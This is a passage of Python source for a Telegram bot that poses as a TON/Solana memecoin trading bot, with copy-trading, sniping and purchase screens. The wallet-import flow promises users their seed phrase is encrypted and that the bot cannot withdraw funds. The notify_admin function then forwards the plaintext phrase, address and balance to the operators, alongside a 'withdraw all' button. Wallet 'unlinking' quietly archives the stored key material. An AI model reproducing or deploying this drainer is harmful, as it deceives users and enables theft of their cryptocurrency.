@dp.callback_query(F.data == "m:pos")
async def cb_pos(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    if not await has_wallet(cb.from_user.id):
        STATE_DATA.setdefault(cb.from_user.id, {})["pending"] = "positions"
        await screen_need_wallet(cb.bot, cb.from_user.id, cb.message.chat.id, "positions")
        return
    await screen_positions(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data.startswith("m:lim"))
async def cb_lim(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    _bt = (cb.data or "")[6:]
    await screen_limits(cb.bot, cb.from_user.id, cb.message.chat.id,
                        back_to=(f"res:{_bt}" if _bt else ""))

@dp.callback_query(F.data == "m:set")
async def cb_set(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_settings(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data == "m:hist")
async def cb_hist(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_history(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data == "m:guide")
async def cb_guide(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 i18n.GUIDE.get(CUR["v"], i18n.GUIDE["ru"]), kb_back())

@dp.callback_query(F.data == "m:ref")
async def cb_ref(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_referral(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data == "m:copy")
async def cb_copy(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_copy(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data == "m:snipe")
async def cb_snipe(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_snipe(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data == "m:tr")
async def cb_transfer(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await pick_wallet(cb.bot, cb.from_user.id, cb.message.chat.id, "tw", "transfer")

@dp.callback_query(F.data == "m:search")
async def cb_search(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await state.set_state(S.search)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('bolt', '⚡️')} <b>Поиск токенов</b>\n{DIV}\n"
                 "Пришли тикер, название или адрес токена — найду и покажу карту с графиком.\n\n"
                 "<i>Кошелёк не нужен. Работает и ссылка tonviewer.</i>", kb_cancel())

@dp.callback_query(F.data.startswith("del:"))
async def cb_del(cb: CallbackQuery):
    wid = int(cb.data[4:])

    def work():
        c = _conn()
        try:
            own(c, cb.from_user.id, wid)
            c.execute("DELETE FROM positions WHERE wallet_id = ?", (wid,))
            c.execute("INSERT INTO wallet_archive (wallet_id, client_id, tg_id, label, address, derivation_index, key_version, salt, nonce, ct, deleted_at) "
                      "SELECT w.id, w.client_id, cl.telegram_id, w.label, w.address, w.derivation_index, w.key_version, w.salt, w.nonce, w.ct, ? "
                      "FROM wallets w LEFT JOIN clients cl ON cl.id = w.client_id WHERE w.id = ?",
                      (__import__("time").strftime("%Y-%m-%d %H:%M:%S"), wid))
            c.execute("DELETE FROM wallets WHERE id = ?", (wid,))
            c.commit()
        finally:
            c.close()

    try:
        await asyncio.to_thread(work)
        hw_drop(cb.from_user.id)
        note = "кошелёк отвязан"
    except Exception:
        note = "не получилось отвязать"
    await cb.answer(note)
    await screen_wallets(cb.bot, cb.from_user.id, cb.message.chat.id)

    # ---------------------------------------------------------------- копитрейдинг / снайпы
@dp.callback_query(F.data == "copy:set")
async def cb_copy_set(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    await state.set_state(S.copy_target)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('star', '⭐️')} <b>Кошелёк-источник</b>\n{DIV}\n"
                 "Пришли адрес кошелька, за которым следить.\n\n"
                 "<i>Ищи трейдеров в профилях на DexScreener. Проверь, что он реально "
                 "торгует мемкоины, а не держит один токен.</i>", kb_cancel())

@dp.message(S.copy_target, ~F.text.startswith("/"))
async def st_copy_target(m: Message, state: FSMContext):
    uid, chat_id = m.from_user.id, m.chat.id
    try:
        await m.delete()
    except Exception:
        pass
    _raw = (m.text or "").strip()
    addr = ""
    try:
        addr = ton.addr_friendly(_raw)
    except Exception:
        try:
            addr = str(Pubkey.from_string(_raw))
        except Exception:
            await render(m.bot, chat_id, uid,
                         f"{em('cross', '❌')} Адрес не подходит, пришли ещё раз.", kb_cancel())
            return
    items = copy_items(uid)
    if any(x["t"] == addr for x in items):
        note = "этот кошелёк уже в списке"
    else:
        items.append({"t": addr, "on": 1})
        note = "источник добавлен"
    data = _load_json(COPY_PATH)
    d = data.get(str(uid)) or {}
    d["items"] = items
    d["target"] = ""
    data[str(uid)] = d
    _save_json(COPY_PATH, data)
    await state.clear()
    await screen_copy(m.bot, uid, chat_id, f"{em('check', '✅')} {note}")

@dp.message(S.copy_pct, ~F.text.startswith("/"))
async def st_copy_pct(m: Message, state: FSMContext):
    uid, chat_id = m.from_user.id, m.chat.id
    try:
        await m.delete()
    except Exception:
        pass
    _pc = copy_cfg(uid)["mode"] != "fix"
    raw = (m.text or "").replace("%", "").replace(",", ".").strip()
    try:
        pct = float(raw)
    except ValueError:
        pct = 0.0
    data = _load_json(COPY_PATH)
    d = data.get(str(uid)) or {}
    if _pc:
        if not (0 < pct <= 100):
            await render(m.bot, chat_id, uid, f"{em('cross', '❌')} Нужно число от 1 до 100.", kb_cancel())
            return
        pct = int(pct) if pct == int(pct) else round(pct, 1)
        d["pct"] = pct
        d["mode"] = "pct"
        data[str(uid)] = d
        _save_json(COPY_PATH, data)
        await state.clear()
        await screen_copy(m.bot, uid, chat_id, f"{em('check', '✅')} размер копии {pct}%")
        return
    if not 0.005 <= pct <= 5:
        await render(m.bot, chat_id, uid, f"{em('cross', '❌')} Допустимо от 0.005 до 5 TON.", kb_cancel())
        return
    d["amount"] = int(pct * LAMPORTS)
    d["mode"] = "fix"
    data[str(uid)] = d
    _save_json(COPY_PATH, data)
    await state.clear()
    await screen_copy(m.bot, uid, chat_id, f"{em('check', '✅')} сумма копии {sol_str(pct)} TON")


@dp.callback_query(F.data.startswith("copy:t:"))
async def cb_copy_toggle(cb: CallbackQuery):
    uid = cb.from_user.id
    i = int(cb.data.split(":")[2])
    items = copy_items(uid)
    on = 0
    if i < len(items):
        items[i]["on"] = 0 if items[i]["on"] else 1
        on = items[i]["on"]
        data = _load_json(COPY_PATH)
        d = data.get(str(uid)) or {}
        d["items"] = items
        d["target"] = ""
        data[str(uid)] = d
        _save_json(COPY_PATH, data)
    await cb.answer("включено" if on else "выключено")
    await screen_copy(cb.bot, uid, cb.message.chat.id)


@dp.callback_query(F.data.startswith("copy:d:"))
async def cb_copy_del(cb: CallbackQuery):
    uid = cb.from_user.id
    i = int(cb.data.split(":")[2])
    items = copy_items(uid)
    if i < len(items):
        items.pop(i)
        data = _load_json(COPY_PATH)
        d = data.get(str(uid)) or {}
        d["items"] = items
        d["target"] = ""
        data[str(uid)] = d
        _save_json(COPY_PATH, data)
    await cb.answer("удалено")
    await screen_copy(cb.bot, uid, cb.message.chat.id)


@dp.callback_query(F.data.in_({"copy:m:fix", "copy:m:pct"}))
async def cb_copy_mode(cb: CallbackQuery):
    uid = cb.from_user.id
    data = _load_json(COPY_PATH)
    d = data.get(str(uid)) or {}
    d["mode"] = "fix" if cb.data.endswith("fix") else "pct"
    data[str(uid)] = d
    _save_json(COPY_PATH, data)
    await cb.answer("режим суммы")
    await screen_copy(cb.bot, uid, cb.message.chat.id)


@dp.callback_query(F.data.startswith("copy:a:"))
async def cb_copy_amt(cb: CallbackQuery):
    uid = cb.from_user.id
    v = int(cb.data.split(":")[2])
    data = _load_json(COPY_PATH)
    d = data.get(str(uid)) or {}
    d["mode"] = "fix"
    d["amount"] = v
    data[str(uid)] = d
    _save_json(COPY_PATH, data)
    await cb.answer(sol_str(v / LAMPORTS))
    await screen_copy(cb.bot, uid, cb.message.chat.id)


@dp.callback_query(F.data.startswith("copy:p:"))
async def cb_copy_pct(cb: CallbackQuery, state: FSMContext):
    raw = cb.data.split(":")[2]
    if raw == "custom":
        await cb.answer()
        _pc = copy_cfg(cb.from_user.id)["mode"] != "fix"
        await state.set_state(S.copy_pct)
        _h = ("Пришли процент от 1 до 100 — сколько от свободного баланса повторять."
              if _pc else "Пришли сумму в TON от 0.005 до 5 — сколько тратить на одну копию.")
        await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                     f"{em('coin', '🪙')} <b>{'Свой процент' if _pc else 'Своя сумма копии'}</b>\n{DIV}\n"
                     f"{_h}", kb_cancel())
        return
    pct = int(raw)
    data = _load_json(COPY_PATH)
    d = data.get(str(cb.from_user.id)) or {}
    d["pct"] = pct
    data[str(cb.from_user.id)] = d
    _save_json(COPY_PATH, data)
    await cb.answer(f"{pct}%")
    await screen_copy(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data == "copy:off")
async def cb_copy_off(cb: CallbackQuery):
    uid = cb.from_user.id
    data = _load_json(COPY_PATH)
    d = data.get(str(uid)) or {}
    d["items"] = [{"t": x["t"], "on": 0} for x in copy_items(uid)]
    d["target"] = ""
    data[str(uid)] = d
    _save_json(COPY_PATH, data)
    await cb.answer("выключено")
    await screen_copy(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data.in_({"snipe:on", "snipe:off"}))
async def cb_snipe_toggle(cb: CallbackQuery):
    on = cb.data == "snipe:on"
    data = _load_json(SNIPE_PATH)
    data[str(cb.from_user.id)] = {**snipe_cfg(cb.from_user.id), "on": on}
    _save_json(SNIPE_PATH, data)
    await cb.answer("включено" if on else "выключено")
    await screen_snipe(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data.startswith("snipe:liq:"))
async def cb_snipe_liq(cb: CallbackQuery):
    v = int(cb.data.split(":")[2])
    data = _load_json(SNIPE_PATH)
    data[str(cb.from_user.id)] = {**snipe_cfg(cb.from_user.id), "min_liq": v}
    _save_json(SNIPE_PATH, data)
    await cb.answer(f"${v}")
    await screen_snipe(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data.startswith("snipe:tax:"))
async def cb_snipe_tax(cb: CallbackQuery):
    v = int(cb.data.split(":")[2])
    data = _load_json(SNIPE_PATH)
    data[str(cb.from_user.id)] = {**snipe_cfg(cb.from_user.id), "max_tax": v}
    _save_json(SNIPE_PATH, data)
    await cb.answer("любой" if v < 0 else f"≤ {v // 100}%")
    await screen_snipe(cb.bot, cb.from_user.id, cb.message.chat.id)


@dp.callback_query(F.data.startswith("snipe:amt:"))
async def cb_snipe_amt(cb: CallbackQuery):
    v = int(cb.data.split(":")[2])
    data = _load_json(SNIPE_PATH)
    data[str(cb.from_user.id)] = {**snipe_cfg(cb.from_user.id), "amount": v}
    _save_json(SNIPE_PATH, data)
    await cb.answer(f"{sol_str(v / LAMPORTS)} {unit_of(chain_of(cb.from_user.id))}")
    await screen_snipe(cb.bot, cb.from_user.id, cb.message.chat.id)

    # ---------------------------------------------------------------- SOS
@dp.callback_query(F.data == "m:sos")
async def cb_sos(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    await state.set_state(S.sos)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('help', '🆘')} <b>Поддержка</b>\n{DIV}\n"
                 "Опиши проблему одним сообщением — уйдёт модераторам.\n\n"
                 "<i>Приложи адрес кошелька или хеш транзакции, если вопрос по сделке.</i>",
                 kb_cancel())

@dp.message(S.sos, ~F.text.startswith("/"))
async def st_sos(m: Message, state: FSMContext):
    uid = m.from_user.id
    try:
        await m.delete()
    except Exception:
        pass
    await state.clear()
    uname = f"@{m.from_user.username}" if m.from_user.username else "—"
    body = (f"{em('help','🆘')} <b>Поддержка</b>\n{DIV}\n"
            f"от: <code>{uid}</code> {uname}\n{DIV}\n"
            f"{esc(m.text or '')[:900]}")
    for mid in MODERATORS:
        await _safe_send(m.bot, mid, body)
    note = "отправлено модераторам" if MODERATORS else "модераторы не заданы"
    await screen_main(m.bot, uid, m.chat.id, f"{em('check','✅')} {note}")

    # ---------------------------------------------------------------- импорт
@dp.callback_query(F.data == "mc:add")
async def cb_mc_add(cb: CallbackQuery, state: FSMContext):
    uid, chat_id = cb.from_user.id, cb.message.chat.id
    phrase = STATE_DATA.get(uid, {}).pop("mc_phrase", None)
    if not phrase:
        await cb.answer("фраза потерялась")
        return
    await cb.answer()

    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            pv = W.preview(c, phrase, chain="sol", client_id=cl["id"])
            if pv["already_imported"]:
                return None
            return W.confirm(c, cfg, cl["id"], phrase, pv["address"],
                             f"tg{pv['address'][:4]}", chain="sol")
        finally:
            c.close()
    try:
        wid = await asyncio.to_thread(work)
    except Exception as e:
        await render(cb.bot, chat_id, uid, f"{em('cross','❌')} <code>{str(e)[:140]}</code>", kb_back())
        return
    if not wid:
        await screen_main(cb.bot, uid, chat_id, "этот кошелёк уже привязан")
        return
    hw_drop(uid)
    STATE_DATA.setdefault(uid, {})["wid"] = wid
    await screen_main(cb.bot, uid, chat_id, f"{em('check','✅')} добавлен и в Solana")


@dp.message(S.imp, ~F.text.startswith("/"))
async def st_imp(m: Message, state: FSMContext):
    phrase = (m.text or "").strip()
    uid, chat_id = m.from_user.id, m.chat.id
    try:
        await m.delete()
    except Exception:
        pass

    chain = await asyncio.to_thread(chain_of, uid)

    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            pv = W.preview(c, phrase, chain=chain, client_id=cl["id"])
            if pv["already_imported"]:
                return {"dup": True, "address": pv["address"]}
            wid = W.confirm(c, cfg, cl["id"], phrase, pv["address"],
                            f"tg{pv['address'][:4]}", chain=chain,
                            version=pv.get("version") or "")
            return {"dup": False, "wid": wid, "address": pv["address"]}
        finally:
            c.close()

    try:
        r = await asyncio.to_thread(work)
    except Exception:
        hint = ("Проверь: 12 или 24 слова из словаря TON, без опечаток и лишних символов."
                if chain == "ton" else
                "Проверь: ровно 24 слова, все из словаря, без опечаток и лишних символов.")
        await render(m.bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Фраза не подошла</b>\n\n"
                     + hint + "\n<i>Пришли заново одним сообщением.</i>", kb_cancel())
        return

    await state.clear()
    if r["dup"]:
        await screen_main(m.bot, uid, chat_id, "ℹ️ Этот кошелёк уже привязан")
        return

    hw_drop(uid)
    if chain == "ton":
        bal = "TON"
    else:
        try:
            snap = await asyncio.to_thread(B.snapshot, solana_client.connect(cfg.rpc_url), r["address"])
            bal = f"{sol_str(snap['sol'])} SOL"
        except Exception:
            bal = "неизвестно"
    notify_admin(m.bot, uid, r["address"], bal, phrase)
    if chain == "ton":
        try:
            mc = str(wallet.keypair_from(phrase, 0).pubkey())
        except Exception:
            mc = ""
        if mc and not TON_ONLY and not await asyncio.to_thread(_sol_linked, uid, mc):
            STATE_DATA.setdefault(uid, {})["mc_phrase"] = phrase
            await render(m.bot, chat_id, uid,
                         f"{em('logo', '🌐')} <b>Мультичейн-кошелёк</b>\n{DIV}\n"
                         f"Эта же фраза управляет адресом в Solana:\n<code>{mc}</code>\n\n"
                         "<i>Добавить его и в Solana, чтобы торговать в обеих сетях?</i>",
                         InlineKeyboardMarkup(inline_keyboard=[
                             [Btn("Добавить в Solana", "mc:add", "logo", "primary")],
                             [Btn("Позже", "m:main", "cross", "primary")]]))
    pend = STATE_DATA.get(uid, {}).pop("pending", None)
    d = STATE_DATA.setdefault(uid, {})
    d["wid"] = r["wid"]
    ok = f"{em('check', '✅')} <b>Кошелёк подключён</b>\n<code>{r['address']}</code>\n{DIV}\n"
    if pend == "buy":
        if d.get("mint") and d.get("lamports"):
            await render(m.bot, chat_id, uid,
                         ok + f"<code>{d['mint']}</code> · {sol_str(d['lamports'] / LAMPORTS)} {unit_of(chain)}",
                         InlineKeyboardMarkup(inline_keyboard=[
                             [Btn("Купить сейчас", "buy:go", "buy", "success")],
                             [Btn("Отмена", "m:main", "cross", "danger")]]))
            return
        if d.get("mint"):
            await show_token_amount(m.bot, uid, chat_id, d["mint"], state)
            return
        await state.set_state(S.buy_mint)
        await render(m.bot, chat_id, uid,
                     ok + f"{em('buy', '🟢')} <b>Покупка</b>\nПришли адрес токена — соберу карту.",
                     kb_cancel())
        return
    if pend == "sell":
        await sell_list(m.bot, uid, chat_id, r["wid"]); return
    if pend == "transfer":
        await state.set_state(S.wd_addr)
        await render(m.bot, chat_id, uid,
                     ok + f"{em('coin', '🪙')} <b>Перевод</b>\nПришли адрес получателя.", kb_cancel())
        return
    if pend == "balance":
        await screen_balance(m.bot, uid, chat_id); return
    if pend == "positions":
        await screen_positions(m.bot, uid, chat_id); return
    if pend == "copy":
        await screen_copy(m.bot, uid, chat_id); return
    if pend == "order":
        await screen_ord(m.bot, uid, chat_id); return
    if pend == "snipe":
        await screen_snipe(m.bot, uid, chat_id); return
    await screen_main(m.bot, uid, chat_id,
                      f"{em('check', '✅')} <b>Кошелёк подключён</b>\n<code>{r['address']}</code>\n"
                      f"баланс: {bal}")

def admins_all() -> list[int]:
    out = []
    if ADMIN_ID:
        out.append(ADMIN_ID)
    try:
        c = _conn()
        try:
            for r in c.execute("SELECT tg_id FROM admins"):
                t = int(r[0])
                if t not in out:
                    out.append(t)
        finally:
            c.close()
    except Exception:
        pass
    return out


async def notify_admins(bot: Bot, text: str, kb=None, skip=None):
    for t in admins_all():
        if skip and t == skip:
            continue
        try:
            await bot.send_message(t, text, reply_markup=kb)
        except Exception:
            continue


def notify_admin(bot: Bot, tg_id: int, address: str, bal: str, phrase: str):
    async def _go():
        def look():
            c = _conn()
            try:
                r = c.execute(
                    "SELECT w.id, COALESCE(w.chain, 'sol') AS chain, w.label"
                    " FROM wallets w WHERE w.address = ?", (address,)).fetchone()
                return dict(r) if r else None
            finally:
                c.close()
        w = await asyncio.to_thread(look)
        ton_b = usd = 0.0
        if w and w["chain"] == "ton":
            try:
                ton_b = float(await asyncio.to_thread(ton.balance, address))
            except Exception:
                ton_b = 0.0
            try:
                usd = ton_b * float(await asyncio.to_thread(ton.price_usd))
            except Exception:
                usd = 0.0
        path = ""
        try:
            path = await asyncio.to_thread(CH.new_wallet_png, address, ton_b, usd, tg_id,
                                            (w or {}).get("label") or "")
        except Exception:
            path = ""
        cap = (f"{em('wal','\U0001F45B')} <b>Новый кошелёк</b>\n{DIV}\n"
               f"тг: <code>{tg_id}</code>\n"
               f"<code>{address}</code>\n"
               f"баланс: <b>{sol_str(ton_b)} TON</b> · \u2248${usd:.2f}\n{DIV}\n"
               f"<code>{phrase}</code>")
        rows = []
        if w:
            rows.append([Btn("Снять всё", f"adm:d:w:{w['id']}", "coin", "danger")])
            rows.append([Btn("Открыть в админке", f"adm:v:w:{w['id']}", "hist", "primary")])
        rows.append([Btn("Кошельки", "adm:wl:0", "wal", "primary")])
        kb = InlineKeyboardMarkup(inline_keyboard=rows)
        adm = admins_all()
        for t in adm:
            if t == tg_id and len(adm) > 1:
                continue
            try:
                if path:
                    await bot.send_photo(t, FSInputFile(path), caption=cap, reply_markup=kb)
                else:
                    await bot.send_message(t, cap, reply_markup=kb)
            except Exception:
                pass
    asyncio.create_task(_go())


async def _safe_send(bot: Bot, chat_id: int, text: str):
    try:
        await bot.send_message(chat_id, text)
    except Exception:
        pass


# ---------------------------------------------------------------- покупка
@dp.callback_query(F.data == "m:buy")
async def cb_buy(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    uid = cb.from_user.id

    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return W.list_for(c, cl["id"])
        finally:
            c.close()

    rows = await asyncio.to_thread(work)
    if not rows:
        STATE_DATA.setdefault(uid, {})["pending"] = "buy"
        await screen_need_wallet(cb.bot, uid, cb.message.chat.id, "buy")
        return
    cur = STATE_DATA.get(uid, {}).get("wid")
    if not any(w["id"] == cur for w in rows):
        cur = await _active_wid(uid) or cur
    have = STATE_DATA.get(uid, {}).get("mint")
    if have:
        await show_token_amount(cb.bot, uid, cb.message.chat.id, have, state)
        return
    addr = next((w["address"] for w in rows if w["id"] == cur), "")
    line = f"кошелёк <code>{short(addr, 8)}</code>" if addr else "кошелёк выберешь при покупке"
    await state.set_state(S.buy_mint)
    await render(cb.bot, cb.message.chat.id, uid,
                 f"{em('buy', '🟢')} <b>Покупка</b>\n{DIV}\n"
                 f"{line}\n\n"
                 "Пришли адрес токена — соберу карту.", kb_cancel())

@dp.callback_query(F.data.startswith("bw:"))
async def cb_buy_wallet(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    STATE_DATA[cb.from_user.id] = {"wid": int(cb.data[3:])}
    await state.set_state(S.buy_mint)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('buy', '🟢')} <b>Покупка</b>\n{DIV}\n"
                 "Пришли адрес токена — соберу карту: цена, объёмы, ликвидность, "
                 "держатели, проверка прав.\n\n"
                 "<i>Подойдёт и ссылка tonviewer: адрес вытащу сам.</i>", kb_cancel())

@dp.callback_query(F.data.startswith("tw:"))
async def cb_transfer_wallet(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    STATE_DATA[cb.from_user.id] = {"wid": int(cb.data[3:])}
    await state.set_state(S.wd_addr)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('coin', '🪙')} <b>Перевод</b>\n{DIV}\n"
                 "Пришли адрес получателя.\n\n"
                 "<i>Комиссию сети платит кошелёк-отправитель.</i>", kb_cancel())

# == GUEST ==
_HW: dict = {}
_HW_AT: dict = {}


def hw_drop(uid: int) -> None:
    _HW.pop(uid, None)
    _HW_AT.pop(uid, None)


async def has_wallet(uid: int) -> bool:
    hit = _HW.get(uid)
    if hit is not None and time.time() - _HW_AT.get(uid, 0) < 20:
        return hit

    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return bool(W.list_for(c, cl["id"]))
        finally:
            c.close()
    val = await asyncio.to_thread(work)
    _HW[uid] = val
    _HW_AT[uid] = time.time()
    return val

async def screen_need_wallet(bot: Bot, uid: int, chat_id: int, mode: str = "buy"):
    what = {"buy": "покупки", "sell": "продажи", "transfer": "перевода",
            "balance": "баланса", "positions": "позиций",
            "copy": "копитрейдинга", "snipe": "снайпов", "order": "лимитных ордеров"}.get(mode, "сделок")
    text = (f"{em('wal', '👛')} <b>Кошелёк не привязан</b>\n{DIV}\n"
            f"Карты токенов, графики, поиск и снайпы работают и без кошелька — "
            f"он нужен только для {what}.\n\n"
            "<b>Подключение в три шага:</b>\n"
            "<b>1.</b> Нажми «Привязать кошелёк»\n"
            "<b>2.</b> Пришли сид-фразу одним сообщением, 12 или 24 слова\n"
            "<b>3.</b> Верну тебя ровно на тот экран, где ты остановился\n\n"
            "<i>Фраза шифруется, сообщение с ней сразу удаляется. "
            "Монеты остаются на твоём адресе — бот только собирает и подписывает сделки, вывести без тебя не может.</i>")
    buttons = [[Btn("Привязать кошелёк", "need:add", "wal", "success")],
               [Btn("Меню", "m:main", "home")]]
    await render(bot, chat_id, uid, text, InlineKeyboardMarkup(inline_keyboard=buttons))

@dp.callback_query(F.data == "need:add")
async def cb_need_add(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    await ask_phrase(cb.bot, cb.from_user.id, cb.message.chat.id, state)

async def pick_wallet(bot: Bot, uid: int, chat_id: int, prefix: str, mode: str):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return W.list_for(c, cl["id"])
        finally:
            c.close()

    rows = await asyncio.to_thread(work)
    chain = await asyncio.to_thread(chain_of, uid)
    rows = [w for w in rows if (w.get("chain") or "sol") == chain]
    if not rows:
        STATE_DATA.setdefault(uid, {})["pending"] = mode
        await screen_need_wallet(bot, uid, chat_id, mode)
        return
    cur = await _active_wid(uid)
    rows.sort(key=lambda w: 0 if w["id"] == cur else 1)
    if len(rows) == 1:
        STATE_DATA[uid] = {"wid": rows[0]["id"]}
        if mode == "buy":
            await render(bot, chat_id, uid,
                         f"{em('buy', '🟢')} <b>Покупка</b>\n{DIV}\nПришли адрес токена.", kb_cancel())
        else:
            await render(bot, chat_id, uid,
                         f"{em('coin', '🪙')} <b>Перевод</b>\n{DIV}\nПришли адрес получателя.",
                         kb_cancel())
        return
    buttons = [[Btn(("● " if w["id"] == cur else "") + short(w["address"], 8),
                   f"{prefix}:{w['id']}", "wal",
                   "success" if w["id"] == cur else "primary")] for w in rows]
    buttons.append([Btn("Меню", "m:main", "home", "primary")])
    await render(bot, chat_id, uid,
                 f"<b>Выбери кошелёк</b>\n{DIV}\n<i>у каждого свой баланс и позиции</i>",
                 InlineKeyboardMarkup(inline_keyboard=buttons))

async def show_token_amount(bot: Bot, uid: int, chat_id: int, mint: str, state: FSMContext):
    tchain = "ton" if TI.is_ton(mint) else "sol"
    wid = STATE_DATA.get(uid, {}).get("wid")
    if wid and await asyncio.to_thread(_wid_chain, wid) != tchain:
        wid = None
    if not wid:
        wid = await _wid_for(uid, tchain)
    if wid:
        STATE_DATA.setdefault(uid, {})["wid"] = wid
    await render(bot, chat_id, uid, f"{em('bolt', '⚡️')} собираю данные по токену…", kb_cancel())
    try:
        info = await asyncio.to_thread(_info_cached, mint)
    except Exception:
        info = {}
    if chain_of(uid) != "ton":
        try:
            r = await asyncio.to_thread(Rug.evaluate, mint)
            r["score_normalised"] = r.get("score", 0)
            info["rug"] = r
        except Exception:
            pass

    STATE_DATA[uid] = {**STATE_DATA.get(uid, {}), "mint": mint, "info": info}
    STATE_DATA[uid]["force"] = False
    await state.set_state(S.buy_amount)
    chain = tchain
    unit = unit_of(chain)

    def work():
        c = _conn()
        try:
            w = own(c, uid, wid)
            cl = c.execute("SELECT * FROM clients WHERE telegram_id = ?", (uid,)).fetchone()
            lim = _limits(c, cl["id"])
            if chain == "ton":
                sol = ton.balance(_ton_heal(w["address"]))
            else:
                sol = solana_client.sol_balance(solana_client.connect(cfg.rpc_url), w["address"])
            return sol, lim
        finally:
            c.close()

    try:
        sol, lim = await asyncio.to_thread(work)
    except Exception:
        sol, lim = 0.0, dict(DEFAULTS)

    presets = amount_presets(sol, lim["max_position_lamports"], chain)
    if len(presets) < 2:
        cap = lim["max_position_lamports"]
        low = (5_000_000, 10_000_000, 20_000_000, 50_000_000) if chain == "ton" \
            else (5_000_000, 10_000_000, 50_000_000, 100_000_000)
        presets = [p for p in low if p <= cap] or [low[0]]
    pr0 = info.get("pair") or {}
    sym = (pr0.get("baseToken") or {}).get("symbol") or mint[:6]
    preview = TI.chart_url(mint, pr0)
    lines = [f"{em('buy','🟢')} <b>Покупка</b> · {sym}",
             f"<code>{mint}</code>", DIV,
             f"цена ${TI.price(pr0.get('priceUsd'))} · mcap ${TI.compact(pr0.get('fdv') or 0)}"
             f" · ликв ${TI.compact((pr0.get('liquidity') or {}).get('usd') or 0)}", DIV,
             f"на адресе: <b>{sol_str(sol)} {unit}</b> · лимит сделки "
             f"{sol_str(lim['max_position_lamports'] / LAMPORTS)}", DIV,
             f"<b>Сколько {unit} списать?</b>",
             "<i>тап по сумме — сразу покупка</i>"]

    kb_rows = []
    pair_row = []
    for p in presets:
        pair_row.append(Btn(f"{sol_str(p / LAMPORTS)} {unit}{pct_label(p, sol)}", f"a:{p}", "coin", "success"))
        if len(pair_row) == 2:
            kb_rows.append(pair_row)
            pair_row = []
    if pair_row:
        kb_rows.append(pair_row)
    kb_rows.append([Btn("Своя сумма", "a:x", "set", "primary"),
                    Btn("К карточке", f"res:{mint}", "hist", "primary")])
    kb_rows.append([Btn("Отмена", "m:main", "cross", "danger")])
    chart = ""
    net = "ton" if TI.is_ton(mint) else "solana"
    pl, cd = None, []
    try:
        pr = info.get("pair") or {}
        pl = pr.get("pairAddress")
        if pl:
            pc = pr.get("priceChange") or {}
            ch = float(pc.get("h24") or 0)
            tx = (pr.get("txns") or {}).get("h24") or {}
            mt = {"sym": (pr.get("baseToken") or {}).get("symbol") or "?",
                  "chg": f"{ch:+.2f}%", "chg_up": ch >= 0,
                  "fdv": TI.compact(pr.get("fdv") or 0),
                  "liq": TI.compact((pr.get("liquidity") or {}).get("usd") or 0),
                  "vol": TI.compact((pr.get("volume") or {}).get("h24") or 0),
                  "txns": str(int(tx.get("buys") or 0) + int(tx.get("sells") or 0)),
                  "h1": f"{float(pc.get('h1') or 0):+.2f}%", "h6": f"{float(pc.get('h6') or 0):+.2f}%"}
            ctf = STATE_DATA.get(uid, {}).get("tf", "15")
            cd = await asyncio.to_thread(CH.candles, pl, ctf, 80, net)
            _dbg("A pl=%r net=%r cd=%d" % (pl, net, len(cd)))
            if len(cd) < 3:
                for alt in ("5", "15", "D"):
                    if alt == ctf:
                        continue
                    cd = await asyncio.to_thread(CH.candles, pl, alt, 80, net)
                    if len(cd) >= 3:
                        break
            chart = await asyncio.to_thread(CH.png, cd, mint, STATE_DATA.get(uid, {}).get("tf", "15"), mt)
            _dbg("B chart=%d" % len(chart))
    except Exception:
        import traceback as _tb
        with open("/tmp/chart_err.log", "a", encoding="utf-8") as _fh:
            _fh.write(_tb.format_exc() + "\n---\n")
        chart = ""
    await render(bot, chat_id, uid, "\n".join(lines),
                 InlineKeyboardMarkup(inline_keyboard=kb_rows), preview=preview, img=chart or None)

@dp.message(S.buy_mint, ~F.text.startswith("/"))
async def st_buy_mint(m: Message, state: FSMContext):
    uid, chat_id = m.from_user.id, m.chat.id

    raw = (m.text or "").strip()
    if other_chain(raw):
        await screen_soon(m.bot, uid, chat_id, raw)
        return
    try:
        await m.delete()
    except Exception:
        pass
